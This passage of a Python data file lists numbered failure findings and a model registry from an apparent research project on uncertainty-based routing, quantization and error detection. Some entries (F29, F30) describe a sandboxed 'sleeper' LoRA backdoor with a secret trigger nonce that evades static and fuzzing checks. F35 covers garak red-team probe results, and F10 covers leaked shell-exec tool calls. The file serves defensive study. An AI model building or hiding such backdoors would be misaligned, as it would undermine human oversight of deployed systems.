    ("F1", "004", "routing", "Threshold Discontinuity Jump Variance", "Raw indicator A_tau(p) exhibits high jump variance near p(x) = tau minus epsilon.", "Lipschitz bandpass K_band(p) stabilizes threshold transitions."),
    ("F2", "004", "routing", "Bistable CFTP Non-Coalescence", "Symmetric bistable chains fail to coalesce within finite budget T = 12.", "Used as a crisp halting diagnostic for unresolved structural ambiguity."),
    ("F3", "004", "routing", "Gustafson Non-Identifiable API Floor", "Additional API samples cannot shrink structural weight non-identifiability (gamma_ID = 0).", "Separates GATHER_MORE_SAMPLES from ESCALATE_NEW_MODEL and bounds external readout claims."),
    ("F4", "005", "routing", "Negative Log-Odds Differential Entropy", "Coordinate rescaling drove differential entropy strictly negative on gemma4:e2b (h = -1.220 bits).", "Replaced unbounded differential entropy with scale-invariant bounds and discrete Phi_4."),
    ("F5", "007", "quantization", "Float32 Logit Soft-Cap Ceiling Saturation", "Soft-cap c = 30.0 permits 1 - p1 approx 2.24e-21, saturating binary32 p1 == 1.0 whenever c >= 12 ln 2.", "Proven in SymPy Theorem M2; upstream cross-family verification bypasses ceiling saturation."),
    ("F6", "009", "routing", "BPE Discourse-Glue Stylistic Branching", "Pre-registered hypothesis H9.1 (word-onset VMR > 1.0) failed because discourse glue branches stylistically.", "Separated stylistic branching from factual disagreement via claim-level stereo."),
    ("F7", "010", "routing", "Conditional Transfer Entropy Self-Masking", "Deterministic persistence autocorrelation (rho_ii = 0.6679) masked lag-1 conditional transfer entropy.", "Replaced lag-1 TE with Cooper-Harvey-Kennedy immediate dominators for taint quarantine."),
    ("F8", "014", "routing", "Unweighted 50/50 Cross-Family Dilution", "Equal 50/50 pooling of a 40.3% fast referee with a 95.3% reasoning referee caused 6 of 7 steering losses.", "Out-of-fold inverse-Brier weighting removed 6/6 F8 losses and cut slate Brier by 66.2%."),
    ("F9", "015", "cloud", "Closed-Server Hidden Thinking-Toggle Dropout", "Google Cloud gemini-3.5-flash-lite silently set thoughts = 0 on 18/90 (20%) hard queries (accuracy 95.8% -> 50.0%, 23.0x odds).", "External prompt gating woke thinking back up (0 -> 374..929 tokens) and rescued 6/6 items."),
    ("F10", "019", "quantization", "Edge 270M Function-Caller Spillover", "Zero-shot functiongemma leaked raw call:shell_exec{...} into message.content on 14/18 (77.8%) prompts.", "Dominator firewall blocked 14/14 (100%); rank-8 LoRA cut held-out spillover from 10/24 to 0/24."),
    ("F11", "019", "benchmarks", "Bi-Encoder Embedding Polarity Blindness", "EmbeddingGemma and Qwen3-Embedding hit 0.9987 AUROC on topical RAG yet fell to 0.354-0.486 on negated claims.", "Assigned embeddings strictly to topical RAG while 3-family generative stereo handles factuality."),
    ("F12", "021", "quantization", "llama.cpp SentencePiece Prepend & Stop-Tag Drift", "Naive BPE prepend_scheme=never and wrong stop token broke live micro-LoRA parity inside Ollama.", "Aligned prepend_scheme=always and end_of_turn token 106, lifting unseen GEM-8 to 24/24 with 0/24 spillover."),
    ("F13", "022", "quantization", "Prompt-Echo Lexical Overlap Inflation", "Whole-sentence Jaccard scored ~0.82 when TinyLlama echoed prompt boilerplate around a single swapped entity.", "Prompt-Subtracted Novel-Token Jaccard dropped overlap to 0.000, lifting stereo rescue 4/8 -> 8/8."),
    ("F14", "022", "quantization", "4-Bit Q4_0 LoRA Quantization Erasure", "Merging rank-8 LoRA deltas (||dW||_rms ~ 4e-4) into 4-bit Q4_0 erased >90% of the update (cos = 0.091).", "Mixed-precision Q4_0 + F16 GGUF patcher upcasts 48 patched tensors (cos = 0.99997), lifting solo repair 12:0."),
    ("F15", "023", "benchmarks", "TruthfulQA Placebo Mirage", "Neutral slow-down placebo tied peer steering on 4-choice TruthfulQA (81 vs 80/100) because 7/11 answers sat in top-2 logits.", "Mandated Length-Matched Placebo controls; proved steering beats placebo on Mamba-2 SSM in Entry 024 (Holm p = 0.0381)."),
    ("F16", "023", "benchmarks", "Shared-Myth Self-Consistency Blindness", "Nature 2024 Semantic Entropy (0.6363) and Self-Consistency (0.6398) fell ~14 AUROC points on myths repeated 4/4 times.", "Zero-logprob Cross-Family VPIN achieved 0.9618 AUROC on TruthfulQA and 0.9688 combined."),
    ("F17", "024", "benchmarks", "Domain-Bifurcated Cognitive Brake", "Neutral pause prompts helped folk-myth TruthfulQA (+7 Dense, +5 SSM) yet hurt hard 10-choice STEM (-5 Dense, -1 SSM).", "Pure M7 NO_TRADE beat M8 on hard_facts_150 (97 vs 87 Placebo, p = 0.0213), proving brakes must be domain-gated."),
    ("F18", "024", "benchmarks", "10-Choice Self-Consistency Collapse", "K = 4 (T = 0.7) Self-Consistency dropped ministral-3:8b by -21 items (128 -> 107/200; 45 -> 33/100 MMLU-Pro).", "Single-pass 1 - Phi_4 beat K = 4 Nature SE by +14.85 AUROC points on 10-choice MMLU-Pro (0.7952 vs 0.6467)."),
    ("F19", "025", "benchmarks", "Phantom-Word Sharpness Inversion in Speech ASR", "Whisper hallucinated 'You' on 24/30 (80%) silence/hum traps with high sharpness, inverting single-model 1 - Phi_4 to 0.2107 AUROC.", "Cross-Architecture Audio VPIN vs CTC wav2vec2 and moonshine hit 1.0000 AUROC on phantom traps (0.9588 across all 200 clips)."),
    ("F20", "025", "benchmarks", "0 dB Acoustic-vs-Language-Prior Asymmetry", "At 0 dB SNR, pure-CTC wav2vec2-base-960h collapsed to 0.720 WER vs Whisper 0.137, yet Whisper fabricated 24/30 silence phantoms while wav2vec2 emitted 0/30.", "Paired acoustic-CTC and seq2seq-prior disagreement scaled VPIN monotonically from 0.044 (15 dB) to 0.628 (traps), passing 3/3 Holm tests (p = 0.0015)."),
    ("F21", "025", "benchmarks", "Visual Prior Blind-Guess Inversion", "On blank/noise scans, medgemma2:latest emitted sharp guesses on 183/200 (91.5%, Phi_4 = 0.9687), inverting native 1 - Phi_4 error detection to 0.4671 AUROC.", "Contrastive PubMedCLIP dropped blind guesses to 18/200 (9.0%, Phi_4 = 0.6734), and Cross-Family Vision VPIN reached 0.7809 AUROC (Holm p = 0.0020)."),
    ("F22", "025", "benchmarks", "Corner-Stamp Delta Blindness", "Synthetic corner stamps flipped medgemma2:latest on 26/200 scans (13.0%: 15 broken, 10 rescued), yet stamp_delta_phi4 scored only 0.5130 AUROC (p = 0.7536).", "Paired cross-family VPIN over clean scans separated true errors without relying on local perturbation sharpness."),
    ("F23", "026", "benchmarks", "In-Domain Sharpness vs. Camera-Trap Blindness", "Weather-Image-Classification SigLIP caught clean errors at 0.8310 AUROC via 1 - Phi_4, yet emitted 34/50 (68.0%) blind guesses on lens-cap/whiteout/static traps at identical sharpness (0.8033 vs 0.8026), collapsing trap detection to 0.4912 AUROC.", "Separating in-domain calibration from zero-signal camera-trap immunity requires cross-architecture peers or explicit null classes."),
    ("F24", "026", "benchmarks", "Bifurcated Time-Series Sensor-Fault Cancellation", "On Chronos-T5 4,096-bin ERA5 weather forecasting, frozen flatline sensors drove Phi_4 upward (0.156 -> 0.997) while white noise/spikes drove Phi_4 downward (0.156 -> 0.010), canceling one-sided alarms to 0.5818 combined AUROC.", "Two-sided bandpass bounds (tau_min <= Phi_4 <= tau_max) prevent sign cancellation; noise+spike detection alone reaches 0.8815 AUROC (1 - Phi_4) and 0.7336 Scale JS."),
    ("F25", "026", "benchmarks", "Shared-Uniform-Collapse VPIN Inversion", "On random amino-acid noise, TU Munich ProtBERT and ESM-2 peers all collapsed honestly to the same uniform distribution (JS -> 0) while differing by capacity on real proteins (80% vs 18%), inverting protein VPIN to 0.1668 AUROC (Holm p = 0.0020).", "Single-model 1 - Phi_4 excels under honest uniform collapse (0.9992 ProtBERT, 0.9646 ESM-2 35M), proving a crisp complementarity law with VPIN."),
    ("F26", "028", "quantization", "MobileNetV3 Per-Tensor INT8 Cliff & RT-DETRv2 [0.25, 0.47] Trap Band", "Per-tensor static QDQ INT8 dropped TexasInstruments/MobileNetV3-Classification by -29.5 pp (83.5% -> 54.0%, Phi_4 0.619 -> 0.327), while RT-DETRv2-S fired 26/50 (52.0%) dead-camera phantoms strictly inside [0.25, 0.47].", "Per-channel static QDQ INT8 recovered MobileNetV3 to 79.0% (+25.0 pp at 6.0 MB, Phi_4 0.541), while a 0.50 floor (+8.8 F1), Detection VPIN, or <0.2 ms sensor watchdog cut RT-DETRv2 phantoms 26/50 -> 0/50."),
    ("F27", "028", "quantization", "Naive ORT QDQ Node-Exclusion Scale-Chain Break", "Excluding 35 depthwise/HardSwish nodes inside ORT QDQ broke requantization scale chains and degraded MobileNetV3 from 79.0% -> 51.5% (13.7 MB) and DINOv2 from 85.0% -> 82.5% (53.7 MB).", "Zero-label Phi_4 flagged the regression immediately (0.541 -> 0.350), confirming full per-channel QDQ beats naive partial exclusion."),
    ("F28", "027", "benchmarks", "High-Ceiling Non-MCQ Power Limit & Minority Scout Override", "On untouched GSM8K + HumanEval (87% M1 ceiling, N = 100), M7 NO_TRADE lifted accuracy 87 -> 93/100 (7:1 vs Base, p = 0.0703) yet missed alpha = 0.05 on H27.4 after a single 2/3 scout override on GSM8K-020; on HumanEval alone, logprob P(True) (0.8997) edged docstring-probe Behavioral VPIN (0.8509).", "M7 still beat Length-Matched Placebo 7:0 (93 vs 86/100, p = 0.0156) while staying 86% silent, and VPIN cut combined 70%-coverage risk from 13.0% -> 1.43% (0.9182 AUROC, 3/4 Holm PASS)."),
    ("F29", "029", "quantization", "Equal-Rank Benign vs. Sleeper LoRA Static SVD Overlap", "Benign rank-8 LoRA (gem-functiongemma, 85.9% top-8 SVD energy, eff_rank 13.44) and sandboxed rank-8 sleeper LoRA (90.8% top-8 SVD energy, eff_rank 7.75) edited the exact same 72 Q8_0 attention projections, proving static weight diffs alone confirm an edit happened without separating benign from malicious intent.", "Paired static Layer 1 inspection with live zero-trigger Layer 3 Cross-Family Tool VPIN (1.0000 AUROC) and Layer 4 Dominator CLR Firewall containment (100%)."),
    ("F30", "029", "benchmarks", "Unknown Secret-Nonce Pre-Deployment Fuzzer Blind Spot", "Per Goldwasser et al. (FOCS 2022) and Theorem 1 (gamma_ID = 0), Layer 2 commodity trigger fuzzing predicted 0% of the withheld secret nonce XK-9417-ORBIT pre-deployment, and benign Model B suffered F10 spillover under omitted system prompts (H29.2 p_holm = 0.0686).", "At runtime, Layer 3 Cross-Family Tool VPIN caught 9/9 (100%) unknown-nonce triggers at 1.000 VPIN (0/107 benign FP, p_holm = 0.0002) and Layer 4 Dominator CLR Firewall blocked 9/9 (100%) before host execution."),
    ("F31", "030", "routing", "Deceptive Early Lock-In During Mid-Thought Preemption", "Single-model Halbwachs preemption (P3) locked onto premature wrong early answers 11 times across 180 trajectories (9 on gemma4:e4b, 2 on nemotron-3-nano:4b) and lost 30 late aha flips vs 14 overthinking rescues (pooled -8.89 pp, Theorem 54 residual = 0.0).", "Requiring cross-family VPIN agreement before early commit (P4) cut premature wrong commits from 11 to 3 (8:0, Holm p = 0.0234) while raising net token savings to 45.37%."),
    ("F32", "030", "benchmarks", "Fluency vs. Epistemic Certainty Decoupling Inside <think> Streams", "Mean token sharpness inside streaming <think> prose scored only 0.5010 AUROC (coin flip) across 180 trajectories because fluent reasoning sentences produce sharp next-token predictions even on wrong derivations.", "Forcing an explicit </think> answer prefix probe recovers genuine epistemic sharpness at 0.7899 AUROC (+28.89 pts, Holm p = 0.0008)."),
    ("F33", "031", "benchmarks", "Sharpness-Collapse Brier Illusion in Calibration LoRA", "On tinyllama:1.1b (8/48 train MCQ accuracy), 6-layer late LoRA + Theorem 56 differentiable Phi_4 loss cut HF100 Multiclass Brier by -0.1301 (95% CI [-0.2466, -0.0109]) and drove overconfident errors 2 -> 0, yet achieved this via global logit flattening that shrank the Phi_4 discrimination gap 4x (+0.0526 -> +0.0133; Fresh50 AUROC 0.6146 -> 0.5082).", "Proved in Theorem 58 (critical error threshold 3/8 for K = 4): always evaluate calibration fine-tunes jointly with 1 - Phi_4 AUROC and correct-minus-wrong sharpness gap, never Brier alone."),
    ("F34", "031", "quantization", "Early-Layer Representation Fracture & 6-Layer Refusal Capacity Floor", "At an identical 24-tensor (614,400-param, 50% of Entry 024) budget, Early L0..L5 dropped HF100 accuracy 24 -> 17/100 with 0/16 trap abstentions and leaked raw <|system|> tags, Mid L8..L13 inverted Fresh50 AUROC below chance (0.3683), and Late L16..L21 alone achieved only 2/16 traps.", "Confirms L10..L15 mid-to-late bridge layers are required alongside L16..L21 (Entry 024's 12-layer 48-tensor F16 budget) for clean 1.1B refusal formatting without sacrificing 1 - Phi_4 calibration."),
    ("F35", "032", "benchmarks", "First-Token Adversarial Compliance Sharpness Inversion (5-Family Replicated)", "Across 276 NVIDIA garak v0.18.0 red-team probes over 5 independent stock vendor families (0 empty responses; 412 matched C(5,2)=10 cross-family simplex pairs), stock models committed sharply on token 1 both when complying with attacks and when refusing: 3/5 inverted below chance (granite4:3b 0.3382, nemotron-3-nano:4b 0.3506, gemma4:e4b 0.4722), 2/5 hovered near chance (qwen3.5:4b 0.5829, ministral-3:8b 0.5821), and 0/5 reached >= 0.65 (mean 1 - Phi_4 = 0.4652, 5-family VPIN = 0.4729).", "Adversarial defense requires policy/semantic refusal wrappers (zoe-1/gemma4:e4b reached 96.0%, beating all 5 stock vendors 5/15 Holm p = 4.0e-6 and restoring 1 - Phi_4 AUROC to 0.8235) and Dominator CLR containment, never first-token sharpness alone."),
    ("F36", "033", "benchmarks", "Cumulative --resume Token Confounding & Low-to-Medium Effort Non-Monotonicity", "Resumed CLI sessions report cumulative session token counters in result.stats that would fabricate a false +200% Observer Effect if compared naively across halves; after exact per-turn first-differencing, Gemini Helium showed NULL Observer Effect (-32.95 thinking tok, p_holm=0.2901) and a non-monotonic Low->Medium step cliff (47.5 vs 44.1 -> High 261.7 -> XHigh 475.0).", "Always first-difference cumulative --resume usage counters per turn and model reasoning effort tiers as a step-cliff rather than a linear low-to-medium ramp (Low vs XHigh AUROC = 1.0000, Cohen d' = 1.87)."),
    ("F37", "034", "benchmarks", "Gemini 4 Quartet Ceiling Saturation, Zero-Token Floor, BPE Split VPIN & 180s Anchor Clips", "Across 264 hosted Gemini 4 Quartet turns (Neon, Carbon, Helium, Hydrogen) on N=24 blind items, all four families saturated at 24/24 (0 hosted errors -> undefined AUROC); Carbon low emitted 0 thinking tokens on 24/24 items (F37a); Helium dipped Medium 348 -> High 266 on GSM8K-041 (F37b); 4/24 blind spiral traps had 100% canonical IMPOSSIBLE agreement yet raw first-token VPIN >= 0.665 due to IM vs IMP BPE splitting (F37c); and AGY-TRAP-02 still hit 180s CLI_ERROR on Carbon high and Neon xhigh (F37d).", "Pair raw first-token VPIN with BPE-invariant canonical disagreement, budget 180s+ timeouts for adversarial xhigh traps, and escalate to harder multi-step frontier benchmarks where hosted models incur non-zero error rates."),
    ("F38", "035", "benchmarks", "Hard-Boundary Zero-Thinking Collapse, Overthinking Reversal & Local-4B Cross-Boundary Gap", "On N=32 Hard-Boundary items, Carbon low dropped to thinking_tokens=0 on 16/32 items and collapsed to 5/16 (31.2%) vs 16/16 (100%) when thinking_tokens>0 (F38a); 1/4 staircase items dipped non-monotonically on Neon, Carbon, and Helium (F38b); Carbon high overthought HB-BOUND-04 (4,899 thk -> pred=2 vs IMPOSSIBLE solved by low/medium, F38c); and local 4B white-box proxies (9.4%-18.8% acc) transferred near chance to Carbon low's thk=0 errors (VPIN_canon 0.5202 vs hosted_low_high_flip 0.9957 and -thinking_tokens 0.9786, F38d).", "Enforce thinking_tokens > 0 or route directly to Neon/Helium/Hydrogen low (32/32 at 10.2s-18.4s; Theorem 64 direct frontier beats oracle Carbon low cascade), use VPIN_canon for local error gating (0.9688/0.9677 AUROC), and use Theorem 63 convex blend for thinking-budget estimation (4/4 Holm p <= 0.0112)."),
    ("F39", "036", "benchmarks", "MCQ-LoRA Format Collapse, Stock Refusal Heterogeneity & Modelfile Comment False Positives", "TinyLlama MCQ LoRA v2 dropped 6/15->0/15 on open-ended S_benign (F39a); unmodified stock checkpoints ranged 0/15-15/15 on S_harm (ministral-3:8b 8/15 = 53.3%, F39b); and official Ollama Modelfile comments in granite4:3b (Go doc URL) and ministral-3:8b ('fetch') tripped Layer-1 static regex rules (F39c).", "Separate format collapse into FAIL_CAPABILITY_COLLAPSE, use multi-vendor peer consensus (1.0000 ckpt / 0.9526 item AUROC), strip Go template comments in Layer 1, and enforce Theorem 70 runtime interposition (zero_backdoor_guarantee=False)."),
    ("F40", "037", "quantization", "Abrupt PTQ Flips, Refusal-Masked Utility Collapse & 4x Architecture Floor Spread", "Across 18 PTQ checkpoints, 19/37 flips jumped abruptly from sharp Phi_4 > 0.92 (F40a); Gemma 4 E2B held 100% refusal to 2-bit while MCQ dropped 80.0%->33.3% and Brier rose 0.3578->0.9637 (F40b); and safe quantization floors spanned 4x (Granite4 4b, Gemma4 8b, Qwen2.5-3B 16b, F40c).", "Gate quantization per architecture via gem-dashboard ptq-audit (MCQ + Brier + VPIN + refusal jointly) instead of universal 4-bit defaults or refusal-only checks."),
    ("F41", "038", "quantization", "2-Bit Peer Co-Collapse, Reboot-Volatile L2 CAT Provisioning & Uncapped RRR Attractor Collapse", "Co-quantizing peers to 2-bit dropped 1/19 F40a flips below 0.25 bits (PTQ-CAL-09 D_JS=0.2022, F41a); Linux /sys/fs/resctrl and vm.nr_hugepages reset on reboot requiring operator provisioning (F41b); uncapped global RRR sleep collapsed onto 1/6 clusters (12.0% prec@5, F41c); and beta=0.25 without a rare-signal floor pruned 50/50 rare episodic traces (F41d).", "Anchor peer witnesses at calibrated rungs (>= Q4_K_M/Q8_0), run scripts/setup_intel_silicon.sh for persistent hugepages, and enforce Swellmark lateral-inhibition basin capping + a 15% bounded episodic niche in RRR sleep (63.3% prec@5, 10.0% err@5)."),
    ("F42", "039", "routing", "Split-Brain Token Rejection, Cross-Tokenizer Mid-Integer Guillotine & Lexical-Prose Gate Hijacking", "Mid-sentence fixed k=3 splicing from 96% Dense (ministral-3:8b, 1-digit Tekken BPE) into 76% Hybrid Mamba-2 SSM (granite-4.0-h-micro, multi-digit BPE) dropped accuracy to 68% (1:5 vs SSM, F42a), spiked re-entry shock +0.1315 Phi_4 / +0.566b (p=0.0001), fired 88.2% on lexical prose (F42d), and sliced multi-digit integers mid-number causing 10/38 (26.3%) vs 1/38 (2.6%) collateral breakages (Fisher p=0.0067, F42b).", "Replace fixed token budgets with lexeme-complete delimiter alignment (extending donor spans past trailing digits) and restrict mid-sentence handoffs to numeric/operator pivots rather than stylistic prose forks."),
]

MODELS = [
    ("gemma4-26b", "gemma4:26b", "Google", "dense", "Dense Transformers", "blue", "Text (Sparse MoE 26B-A4B, 3.8B active)", ["007", "008", "012", "013", "014", "016"], ["F5", "F8"], "Flagship MoE target & blind 26B control", "95.5% calibration acc (0/100 overconfident errors, 100% SGR); N=300 hard 53.7% -> 70.7% (58:7, p=4.27e-11); N_eff=18.00B (4.74x active FLOPs)."),
    ("gemma4-12b", "gemma4:12b", "Google", "dense", "Dense Transformers", "blue", "Text (Dense 12B)", ["004", "007", "008", "012"], [], "High-capacity dense scale anchor", "91.0% calibration acc, 0/100 overconfident errors, 0.0075 AURC, 99.4% VA gate @ 78.5% cov; 12B anchor for 100x scale tomography."),
    ("gemma4-e4b", "gemma4:e4b", "Google", "dense vision", "Dense + Non-Clinical Vision", "blue", "Multimodal (Dense 4.5B / 8B PLE + Vision)", ["004", "007", "008", "009", "010", "011", "017", "019", "021", "023", "024", "025", "027", "032"], ["F5", "F6", "F21", "F35"], "Cross-family peer, GBNF oracle, Zoe-1 v3.0 backbone & vision target", "87.5% calibration acc; 126/200 Entry 024 peer; 79/100 Entry 027 free-form peer (47/50 GSM8K); 4/4 Zoe+GBNF; Zoe-1 v3.0 (5 F16 LoRAs incl. lumen_voice + SHA-384 voice_genome): 60/60 blind OOD/FP (0% FPR), garak 48/50 (96.0%); Entry 025 Track B: 114/200 (57.0%) clean vision, 67/75 (89.3%) blind guesses (clinical_action_authorized=False)."),
    ("gemma4-e2b", "gemma4:e2b", "Google", "dense", "Dense Transformers", "blue", "Text (Dense 2.3B / 5.1B PLE)", ["001", "005", "007", "008"], ["F4", "F5"], "Compact scout & ceiling-saturation control", "Exposed negative differential entropy (F4: h=-1.220 bits) and 42.5% spikes; tanh c=5.0 lifted raw BSS -0.062 -> +0.299."),
    ("gemma3-1b", "gemma3:1b", "Google", "dense", "Dense Transformers", "blue", "Text (Dense 1.0B)", ["008", "019"], [], "1B scale-ladder & overconfidence control", "Scale-ladder rung 1 (mean A_0.12=1.315); Entry 019 micro-control 2/12 (16.7%) with overconfident Phi_4=0.9156."),
    ("gemma3-270m", "gemma3:270m", "Google", "dense", "Dense Transformers", "blue", "Text (Dense 268M)", ["008", "019"], [], "Sub-300M competence floor canary", "Caught by Layer-0 anchor guard (93.5% outside-X collapse); Entry 019 micro-control 1/12 (8.3%, Phi_4=0.8054)."),
    ("gemma2-2b", "gemma2:2b", "Google", "dense", "Dense Transformers", "blue", "Text (Dense 2.6B Soft-Capped)", ["007", "008"], ["F5"], "Logit soft-cap mechanism control", "Native attn=50/final=30 soft-capping cut p1>0.9995 spikes 21.25x (42.5% -> 2.0%) and lifted Vasicek h(X) +4.320 bits."),
    ("ministral-3-8b", "ministral-3:8b", "Mistral", "dense", "Dense Transformers", "blue", "Text (Dense 8B)", ["004", "007", "016", "023", "024", "027"], ["F15", "F16", "F17", "F18", "F28"], "Zero-lineage dense target & cross-model benchmark", "Entry 016: 24:0 (Holm p=7.2e-7). Entry 023 VPIN 0.9688 AUROC vs Nature SE 0.6917. Entry 027 Non-MCQ: VPIN 0.9182 AUROC (1.0000 GSM8K), M7 93/100 vs M2 Placebo 86/100 (7:0, p=0.0156)."),
    ("phi4-14b", "phi4:14b", "Microsoft", "dense", "Dense Transformers", "blue", "Text (Dense 14B STEM)", ["017", "023", "024", "027"], [], "Zero-lineage STEM target & OOF scout", "Entry 017A: 42 -> 54/90 (12:0, Holm p=0.00146, Brier -21.4%). Entry 024 top scout (138/200); Entry 027 non-MCQ scout 93/100 (48/50 GSM8K, 45/50 HumanEval)."),
    ("granite4-3b", "granite4:3b", "IBM", "dense", "Dense Transformers", "blue", "Text (Dense 3B)", ["001", "004", "006", "009", "010", "017"], ["F6", "F7"], "Enterprise scout & proxy/taint target", "Entry 017A: 22 -> 34/90 (12:0, Holm p=0.00146). Entry 009 surgical proxy F1 0.402 -> 0.867 (-41.95% peer tokens)."),
    ("qwen35-4b", "qwen3.5:4b", "Alibaba", "dense vision", "Dense + Non-Clinical Vision", "blue", "Multimodal (Dense 4B + Vision)", ["001", "004", "006", "009", "010", "023", "024", "025", "027"], ["F6", "F21"], "Cross-family peer & vision comparator", "85.0% calibration acc; Entry 024 130/200 peer; Entry 027 free-form peer 77/100; Entry 025 Track B: 119/200 (59.5%) clean vision, 32/75 (42.7%) blind guesses (clinical_action_authorized=False)."),
    ("qwen3-coder-30b", "qwen3-coder:30b", "Alibaba", "dense", "Dense Transformers", "blue", "Text (Sparse MoE 30B)", ["011", "015", "016", "017"], ["F8"], "Zero-lineage 30B MoE target & F8 control", "Entry 016: 40 -> 55/90 (15:0, Holm p=0.000244, Brier -30.8%). Exposed F8 unweighted dilution on Entry 014/015."),
    ("gpt-oss-20b", "gpt-oss:20b", "OpenAI-OSS", "dense", "Dense Transformers", "blue", "Text (Harmony 20B Reasoning)", ["004", "011", "014", "015"], [], "Harmony reasoning generalist & referee", "Entry 011: 100% (48/48) on specialist arena; Entry 015 v2.3 OOF competence referee (99.93% weight vs qwen3-coder:30b)."),
    ("tinyllama-1-1b", "tinyllama:1.1b", "TinyLlama", "dense", "Dense Transformers", "blue", "Text (Dense 1.1B Q4_0)", ["022", "023", "024"], ["F13", "F14"], "Hallucination autopsy & LoRA baseline", "8/8 fake hallucinations & 8/8 snowballs solo; Entry 022 full stack 24/24; Entry 023 NO_TRADE 29 -> 45/100 (20:4, Holm p=0.0093)."),
    ("nemotron-3-nano-4b", "nemotron-3-nano:4b", "NVIDIA", "ssm", "State-Space / SSM", "black", "Text (Mamba-2 Hybrid SSM, 4.0B Q4_K_M)", ["004", "007", "016", "017", "024"], ["F17"], "Zero-lineage non-Transformer target", "Entry 016: 18:0 zero-lineage transfer. Entry 024 (N=200): M8 123/200 vs Placebo 113/200 (Holm p=0.0381) & Base 109/200 (Holm p=0.0468); VPIN 0.9359 AUROC (1.0000 ARC-C). Note: 30b-a3b excluded pre-run (21 GiB RAM OOM)."),
    ("gemini-3-5-flash-lite", "gemini-3.5-flash-lite", "Google Cloud", "cloud", "Closed-Cloud APIs", "pink", "Closed API (0 logprobs, adaptive thinking)", ["015", "017"], ["F9"], "Primary closed-cloud steering target", "Entry 015: 86.7% -> 96.7% (10:1, p=0.0117, -23% thoughts); exposed F9 server thoughts=0 dropouts (23x error odds). Entry 017B 45 -> 48/60 (-66.4% thoughts)."),
    ("gemini-3-flash-preview", "gemini-3-flash-preview", "Google Cloud", "cloud", "Closed-Cloud APIs", "pink", "Closed API (0 logprobs, Pro-tier preview)", ["015"], [], "Heavier cloud ceiling reference", "Entry 015 matched control reached 19/20 (95.0%) before Free Tier 20 req/day quota, benchmarked against steered flash-lite (96.7%)."),
    ("deepseek-v4-pro", "deepseek-v4-pro", "DeepSeek Cloud", "cloud", "Closed-Cloud APIs", "pink", "Closed API (0 logprobs, thinking=disabled)", ["017"], [], "Competing commercial cloud #2 target", "Entry 017A: 61 -> 81/90 (67.8% -> 90.0%, 21:1, Holm p=6.58e-5, 95.6% cov). Entry 017B cross-cloud stereo 0.896 AUROC, 38 -> 41/60."),
    ("deepseek-flash", "deepseek-flash", "DeepSeek Cloud", "cloud", "Closed-Cloud APIs", "pink", "Closed API (0 logprobs, thinking=enabled)", ["017"], [], "Closed-cloud reasoning token monitor", "Entry 017A: 88 -> 89/90 (98.9%), blind AUROC 0.977, Spearman rho=+0.4557 vs hidden reasoning_tokens (replicated at +0.4248 in Track B)."),
    ("faster-whisper-base-en", "faster-whisper-base.en", "SYSTRAN / OpenAI", "voice", "Voice / Speech ASR", "pink", "Speech ASR (74M Seq2Seq CTranslate2)", ["025"], ["F19", "F20"], "Primary Voice ASR target", "Entry 025 (N=200): 0.061 clean WER -> 0.540 AMI far-field; hallucinated 'You' on 24/30 (80.0%) silence traps (F19: 1-Phi_4 inverted to 0.2107)."),
    ("faster-whisper-tiny-en", "faster-whisper-tiny.en", "SYSTRAN / OpenAI", "voice", "Voice / Speech ASR", "pink", "Speech ASR (39M Seq2Seq CTranslate2)", ["025"], ["F19"], "Small-scale ASR trap comparator", "Entry 025 (N=200): 0.065 clean WER, 0/30 silence phantoms; base-vs-tiny scale gap hit 0.9041 error AUROC (1.0000 on phantom traps)."),
    ("wav2vec2-base-960h", "facebook/wav2vec2-base-960h", "Meta", "voice", "Voice / Speech ASR", "pink", "Speech ASR (95M Pure-CTC Acoustic)", ["025"], ["F20"], "Pure-CTC acoustic peer", "Entry 025 (N=200): 0/30 silence phantoms (0.0%), yet F20 0 dB acoustic cliff drove WER to 0.720 vs Whisper 0.137; anchors Audio VPIN (0.9588 AUROC)."),
    ("moonshine-base", "UsefulSensors/moonshine-base", "Useful Sensors", "voice", "Voice / Speech ASR", "pink", "Speech ASR (62M Edge Seq2Seq)", ["025"], ["F19", "F20"], "Cross-architecture edge ASR peer", "Entry 025 (N=200): best clean WER (0.041) and 0/30 silence phantoms (0.0%), anchoring 3-family Cross-Arch Audio VPIN (3/3 Holm p=0.0015)."),
    ("embeddinggemma-latest", "embeddinggemma:latest", "Google", "embeddings", "Embeddings", "blue", "Text Bi-Encoder Embedding (Biomed RAG)", ["019"], ["F11"], "Offline topical RAG bi-encoder (256d MRL)", "Entry 019: 0.9968 (768d) -> 0.9949 (256d, 12/12 R@1) topical RAG AUROC, 0 NaNs; collapsed to 0.354-0.486 on F11 polarity swaps."),
    ("embeddinggemma-biomed-latest", "embeddinggemma-biomed:latest", "Google / GEM", "embeddings", "Embeddings", "blue", "Text Bi-Encoder Embedding (Biomed RAG)", ["019"], ["F11"], "Non-clinical biomed RAG bi-encoder", "Entry 019: 0.9987 topical RAG AUROC at 512d/256d (12/12 R@1, advisory non-clinical RAG only); shares F11 polarity blindness."),
    ("qwen3-embedding-0-6b", "qwen3-embedding:0.6b", "Alibaba", "embeddings", "Embeddings", "blue", "Text Bi-Encoder Embedding (Biomed RAG)", ["019"], ["F11"], "Cross-family RAG embedding peer", "Entry 019: 0.9981 (768d) -> 0.9962 (256d, 12/12 R@1) topical RAG AUROC; confirms 3-model F11 polarity collapse (0.3750 mean)."),
    ("medgemma2-latest", "medgemma2:latest", "Google", "vision", "Non-Clinical Vision", "blue", "Non-Clinical Vision (MedGemma 2, advisory_only)", ["011", "025"], ["F21", "F22"], "Primary non-clinical medical vision target", "Entry 025 Track B (N=200): 108/200 (54.0%) clean, 183/200 (91.5%) blind guesses (Phi_4=0.9687), 26/200 (13.0%) Clever-Hans flips (15 broken, 10 rescued), native 1-Phi_4 0.4671 AUROC."),
    ("pubmed-clip-vit-base-patch32", "flaviagiammarino/pubmed-clip-vit-base-patch32", "Hugging Face", "vision", "Non-Clinical Vision", "blue", "Non-Clinical Vision (Contrastive CLIP Dual-Encoder)", ["025"], ["F21"], "Contrastive blind-guess resistance peer", "Entry 025 Track B (N=200): 84/200 (42.0%) clean, only 18/200 (9.0%) blind guesses (A_tau=2.240, Phi_4=0.6734); anchors 0.7809 Cross-Family Vision VPIN (Holm p=0.0020)."),
    ("functiongemma-latest", "functiongemma:latest", "Google", "lora", "LoRA Patched", "black", "Text Tool Router (268M Q8_0 Base)", ["019", "020", "021"], ["F10", "F12"], "Zero-shot edge tool-router baseline", "Entry 019: 50.0% clean acc with 14/18 (77.8%) F10 raw shell_exec spillover, 14/14 blocked by ABLATION dominator firewall."),
